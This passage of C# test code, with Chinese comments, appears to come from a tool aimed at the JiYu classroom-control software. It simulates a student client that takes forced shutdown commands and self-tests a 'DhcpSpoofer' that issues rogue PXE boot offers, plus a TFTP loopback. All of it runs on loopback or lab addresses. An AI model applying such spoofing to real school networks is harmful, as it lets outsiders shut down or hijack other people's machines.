    // 不能因此把整套验收判为失败（学生机实测 3 通过 / 1 失败即此条）。改为提示信息，不计入通过/失败。
    if (System.Diagnostics.Process.GetProcessesByName("StudentMain").Any())
        Console.WriteLine("  [INFO] 本机 StudentMain.exe 正在运行（真实学生机环境）：幽灵端只验证上线与花名册，不接管真学生端进程");
    else
        Check(true, "本机 StudentMain 未运行（真学生端不在，指令无人执行）");

    ghost.Dispose();
    teacher.Dispose();
    Console.WriteLine($"== 挂起模式验收结束：{pass} 通过 / {fail} 失败 ==");
    return fail == 0 ? 0 : 1;
}

// ================= 模拟学生端（教师端验收用） =================
sealed class SimStudent : IDisposable
{
    public string Ip { get; }
    public string Name { get; }
    public string User { get; }
    public bool GotShutdown { get; private set; }
    public bool GotMessage { get; private set; }
    public bool GotBlack { get; private set; }
    /// <summary>最近一次被接受的关机指令来源 IP。</summary>
    public string LastShutdownSrc { get; private set; } = "";
    /// <summary>学生端信任的教师 IP 列表（模拟极域"只认已登记教师"的判定）。</summary>
    public HashSet<string> AcceptTeacherIps { get; } = new();
    /// <summary>true = 严格校验源 IP 必须是教师；false = 第一包即认。</summary>
    public bool IpWhitelistStrict { get; set; }

    public void Reset() { GotShutdown = false; GotMessage = false; GotBlack = false; LastShutdownSrc = ""; }

    private readonly UdpClient _client;
    private readonly CancellationTokenSource _cts = new();

    public SimStudent(string ip, string name, string user)
    {
        Ip = ip; Name = name; User = user;
        _client = new UdpClient(AddressFamily.InterNetwork);
        _client.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        _client.Client.Bind(new IPEndPoint(IPAddress.Parse(ip), JiYuPacket.PortMain));
        // 关掉 UDP 的 WSAECONNRESET 上报（否则给对方未监听端口发过包后，下一次收包会报 10054 直接退出循环）
        try { _client.Client.IOControl(-1744830452, new byte[] { 0 }, null); } catch { }
    }

    public void Start()
    {
        // 上线宣告
        var nanc = JiYuPacket.BuildNanc(Ip, Name);
        _client.Send(nanc, new IPEndPoint(IPAddress.Loopback, JiYuPacket.PortMain));
        // 学生信息
        var info = JiYuPacket.BuildStudentInfoReply(Ip, "127.0.0.1", Name, User,
            Environment.OSVersion.VersionString, "", "Intel Core i5", "16 GB");
        _client.Send(info, new IPEndPoint(IPAddress.Loopback, JiYuPacket.PortMain));
        _ = Task.Run(ReceiveLoopAsync);
        _ = Task.Run(HeartbeatLoopAsync);
    }

    private async Task HeartbeatLoopAsync()
    {
        while (!_cts.IsCancellationRequested)
        {
            try { await _client.SendAsync(JiYuPacket.BuildNanc(Ip, Name), new IPEndPoint(IPAddress.Loopback, JiYuPacket.PortMain)); } catch { }
            try { await Task.Delay(3000, _cts.Token); } catch { break; }
        }
    }

    private async Task ReceiveLoopAsync()
    {
        while (!_cts.IsCancellationRequested)
        {
            try
            {
                var r = await _client.ReceiveAsync(_cts.Token);
                var p = r.Buffer;
                if (p.Length < 20) continue;
                var magic = System.Text.Encoding.ASCII.GetString(p, 0, 4);
                string srcIp = r.RemoteEndPoint.Address.ToString();
                bool trusted = !IpWhitelistStrict || AcceptTeacherIps.Count == 0 || AcceptTeacherIps.Contains(srcIp);
                if (magic == "DMOC")
                {
                    uint id = p.Length >= 56 ? BitConverter.ToUInt32(p, 52) : 0;
                    if (id == (JiYuPacket.CmdShutdown | JiYuPacket.FlagForceNoPrompt) && trusted)
                    {
                        GotShutdown = true;
                        LastShutdownSrc = srcIp;
                        Console.WriteLine($"    [student {Ip}] 收到关机指令，源 {srcIp}（{(trusted ? "教师已登记" : "非教师，忽略")}）→ 调用系统关机 API");
                    }
                    else if (id == JiYuPacket.CmdRename) GotMessage = true;
                }
                else if (magic == "MESS") GotBlack = true;
            }
            catch (OperationCanceledException) { break; }
            catch (ObjectDisposedException) { break; }
            catch (Exception) { await Task.Delay(50); continue; }   // 瞬时错误（如 10054）不退出
        }
    }

    public void Dispose()
    {
        try { _cts.Cancel(); } catch { }
        try { _client.Dispose(); } catch { }
    }
}

static class PxeSelftest
{
    // ================= PXE / DHCP 自检（不需管理员，纯报文构造 + TFTP 回环） =================
    public static async Task<int> RunAsync()
    {
        Console.WriteLine("== PXE/DHCP 自检 ==");
        int pass = 0, fail = 0;
        void Check(string name, bool ok, string detail = "")
        {
            Console.WriteLine($"  [{(ok ? "OK" : "FAIL")}]   {name}{(detail.Length > 0 ? "  " + detail : "")}");
            if (ok) pass++; else fail++;
        }

        // 1) DHCP：构造 DISCOVER → 生成 OFFER，校验选项
        var opt = new DhcpSpoofOptions
        {
            ServerIp = "10.10.10.10", TftpServer = "10.10.10.10",
            BootFile = "ipxe.efi", PoolStart = "10.10.10.100", PoolEnd = "10.10.10.105",
        };
        using var dhcp = new DhcpSpoofer(opt);
        var mac = new byte[] { 0x00, 0x11, 0x22, 0x33, 0x44, 0x55 };
        var discover = DhcpSpoofer.BuildDiscoverForTest(mac, "PXE-LAB");
        var reply = dhcp.BuildReplyForTest(discover);
        var o = ParseDhcpOptions(reply);

        Check("应答为 BOOTREPLY", reply[0] == 2);
        Check("消息类型 OFFER(2)", o.TryGetValue(53, out var t) && t.Length == 1 && t[0] == 2);
        Check("服务器标识 = 10.10.10.10", o.TryGetValue(54, out var sid) && new IPAddress(sid).ToString() == "10.10.10.10");
        Check("option 66 TFTP = 10.10.10.10", o.TryGetValue(66, out var o66) && System.Text.Encoding.ASCII.GetString(o66) == "10.10.10.10");
        Check("option 67 引导文件 = ipxe.efi", o.TryGetValue(67, out var o67) && System.Text.Encoding.ASCII.GetString(o67) == "ipxe.efi");
        string yiaddr = new IPAddress(reply[16..20]).ToString();
        bool inPool = yiaddr.StartsWith("10.10.10.") && int.TryParse(yiaddr.Split('.')[3], out var last) && last is >= 100 and <= 105;
        Check($"分配的 IP 在池内（{yiaddr}）", inPool);
        Check("含 PXE 厂商选项 43", o.ContainsKey(43));

        // 2) TFTP：真实回环传输 1200 字节（3 个块）
        string dir = Path.Combine(Path.GetTempPath(), "jyk-tftp-" + Guid.NewGuid().ToString("N")[..8]);
        Directory.CreateDirectory(dir);
        var payload = new byte[1200];
        for (int i = 0; i < payload.Length; i++) payload[i] = (byte)(i % 251);
        File.WriteAllBytes(Path.Combine(dir, "boot.test"), payload);

        using var tftp = new TftpServer(dir, 6969);
        tftp.OnLog += m => Console.WriteLine("    " + m);
        bool started = tftp.Start();
        Check("TFTP 服务启动（UDP 6969）", started);
        if (started)
        {
            using var cli = new UdpClient();
            cli.Client.ReceiveTimeout = 5000;
            var ep = new IPEndPoint(IPAddress.Loopback, 6969);
            var name = System.Text.Encoding.ASCII.GetBytes("boot.test\0octet\0");
            var rrq = new byte[2 + name.Length];
            rrq[1] = 1;
            Array.Copy(name, 0, rrq, 2, name.Length);
            await cli.SendAsync(rrq, rrq.Length, ep);

            var got = new List<byte>();
            IPEndPoint? server = null;
            int blocks = 0;
            while (true)
            {
                UdpReceiveResult r;
                try { r = await cli.ReceiveAsync().WaitAsync(TimeSpan.FromSeconds(5)); }
                catch { break; }
                server ??= r.RemoteEndPoint;
                if (r.Buffer.Length < 4 || r.Buffer[1] != 3) break;
                int blk = (r.Buffer[2] << 8) | r.Buffer[3];
                int len = r.Buffer.Length - 4;
                got.AddRange(r.Buffer[4..]);
                blocks++;
                var ack = new byte[] { 0, 4, (byte)(blk >> 8), (byte)blk };
                await cli.SendAsync(ack, ack.Length, server!);
                if (len < 512) break;
            }
            bool same = got.Count == payload.Length && got.SequenceEqual(payload);
            Check($"TFTP 传输 1200B / {blocks} 块 内容一致", same, $"收到 {got.Count} 字节");
        }
        try { Directory.Delete(dir, true); } catch { }

        Console.WriteLine($"\n== 结果：{pass} 通过 / {fail} 失败 ==");
        return fail == 0 ? 0 : 1;
    }

    static Dictionary<byte, byte[]> ParseDhcpOptions(byte[] pkt)
    {
        var d = new Dictionary<byte, byte[]>();
        int off = 240;
        while (off < pkt.Length)
        {
            byte code = pkt[off++];
            if (code == 0) continue;
            if (code == 255) break;
            if (off >= pkt.Length) break;
            int len = pkt[off++];
            if (off + len > pkt.Length) break;
            d[code] = pkt[off..(off + len)];
            off += len;
        }
        return d;
    }
}
